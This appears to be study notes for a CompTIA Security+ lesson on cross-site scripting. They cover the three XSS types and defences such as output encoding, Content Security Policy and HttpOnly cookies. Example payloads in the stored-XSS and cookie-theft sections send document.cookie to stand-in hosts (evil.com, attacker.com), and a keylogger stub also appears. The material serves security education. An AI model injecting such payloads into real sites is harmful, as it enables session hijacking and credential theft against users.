# Cross-Site Scripting (XSS)
**Professor Messer – CompTIA Security+ SY0-701 – Objective 2.3**

## Overview
Cross-Site Scripting (XSS) is one of the most prevalent web application vulnerabilities, consistently ranking in the OWASP Top 10. It allows attackers to inject malicious scripts into web pages viewed by other users, enabling session hijacking, credential theft, and more. This video explains the types of XSS, how they work, and how to defend against them.

## Key Topics Covered

### What Is XSS?
- XSS occurs when a web application **includes user-supplied data in its output without proper sanitization**, allowing an attacker to inject client-side scripts (typically JavaScript) that execute in another user's browser.
- The victim's browser trusts scripts from the website it's visiting — it can't distinguish legitimate JavaScript from injected malicious JavaScript.
- **Target:** Other users' browsers (not the server directly — this distinguishes XSS from SQLi).

### Why XSS Is Dangerous
- **Session hijacking:** Steal the victim's session cookie → log in as the victim.
- **Credential theft:** Display a fake login form overlaid on the real page.
- **Keylogging:** Capture everything the victim types.
- **Malware delivery:** Redirect the user to a malware-serving site.
- **Defacement:** Alter the appearance of the website for the victim.
- **Data exfiltration:** Read data from the page and send it to the attacker.
- **CSRF facilitation:** Trigger actions on behalf of the victim.

### Types of XSS

#### Reflected XSS (Non-Persistent)
- Malicious script is **reflected off the server** in an immediate response to the victim's request.
- **How it works:**
  1. Attacker crafts a malicious URL containing a script: `https://victim.com/search?q=<script>steal_cookie()</script>`
  2. Attacker tricks the victim into clicking the URL (via phishing, etc.).
  3. The server processes the request and reflects the `q` parameter back in the response HTML (unsanitized).
  4. Victim's browser renders the page and executes the script.
- **Stored?** No — only affects the specific victim who clicks the malicious link.
- **Distribution:** Requires delivering the malicious link to the victim (phishing, forum post).

#### Stored (Persistent) XSS
- Malicious script is **stored in the server** (database, comment system, profile field) and served to every user who views the affected page.
- **How it works:**
  1. Attacker posts a comment containing a script: `Nice post! <script>document.location='https://evil.com/steal?cookie='+document.cookie</script>`
  2. The comment is stored in the database without sanitization.
  3. Every user who visits the page with that comment executes the script.
- **Most dangerous type** — one injection affects many victims automatically.
- **Common targets:** Comment sections, forum posts, user profiles, chat applications.

#### DOM-Based XSS
- The vulnerability is in the **client-side JavaScript** code, not in the server response.
- The server sends a safe page, but client-side JavaScript reads user-controlled data (URL fragment, localStorage) and inserts it into the DOM unsafely.
- **Does not involve the server at all** — the entire attack happens in the browser.
- Example: JavaScript reads `location.hash` and writes it directly to `innerHTML` without sanitization.
- Harder to detect with server-side scanning; requires client-side code review.

### How Attackers Use XSS

#### Cookie Theft and Session Hijacking
```javascript
document.location='https://attacker.com/steal?c='+document.cookie;
```
- Sends the victim's session cookie to the attacker's server.
- Attacker uses the cookie to impersonate the victim.
- **Mitigation:** `HttpOnly` cookie flag — prevents JavaScript from reading cookies.

#### Keylogging
```javascript
document.onkeypress = function(e) { /* send keystrokes to attacker */ };
```

#### Phishing Overlay
- Attacker's script hides the real page and displays a fake login form.
- Credentials are sent to the attacker.

#### BeEF (Browser Exploitation Framework)
- A real-world tool that uses XSS to "hook" browsers and run further exploits.

### Defenses Against XSS

#### Output Encoding (PRIMARY DEFENSE)
- Before inserting any user-supplied data into HTML output, **encode special characters**.
- Convert `<` to `&lt;`, `>` to `&gt;`, `"` to `&quot;`, etc.
- Now `<script>` in user input becomes `&lt;script&gt;` — displayed as text, not executed.
- **Context-aware encoding:** Different contexts (HTML, JavaScript, CSS, URL) require different encoding.

#### Input Validation
- Validate input on both client and server side.
- Reject input containing unexpected characters (HTML tags, JavaScript).
- Defense-in-depth alongside output encoding.

#### Content Security Policy (CSP)
- An HTTP response header that tells the browser **which sources are allowed to execute scripts**.
- `Content-Security-Policy: script-src 'self'` — only scripts from the same origin are allowed.
- Even if an attacker injects a script, CSP prevents the browser from executing it (if properly configured).
- One of the most effective XSS mitigations.

#### HttpOnly Cookie Flag
- Prevents JavaScript from accessing cookies via `document.cookie`.
- Protects against cookie theft via XSS.
- Set on session cookies: `Set-Cookie: sessionid=abc123; HttpOnly; Secure`

#### X-XSS-Protection Header (Legacy)
- Older browsers had a built-in XSS filter controlled by this header.
- Largely deprecated; replaced by CSP.

#### Web Application Firewall (WAF)
- Can detect and block common XSS payloads.
- Not a substitute for proper code-level fixes — can be bypassed.

#### Sandboxing Iframes
- Use the `sandbox` attribute on iframes to restrict what they can do.

### XSS vs. CSRF (Don't Confuse Them)
| | XSS | CSRF |
|---|---|---|
| Injects | Malicious code into the page | Malicious requests using victim's session |
| Trust exploited | User trusts the website | Website trusts the user's browser |
| Execution | In the victim's browser | On the server |
| Main defense | Output encoding, CSP | CSRF tokens, SameSite cookies |

## Why This Topic Matters
XSS is a perennial OWASP Top 10 vulnerability and is heavily tested on Security+. Know the three types (reflected, stored, DOM-based), what makes stored XSS the most dangerous (persists and affects all users), the primary defense (output encoding), and the role of CSP and HttpOnly cookies. Exam questions may describe an attack scenario and ask you to identify the XSS type or pick the best defense.
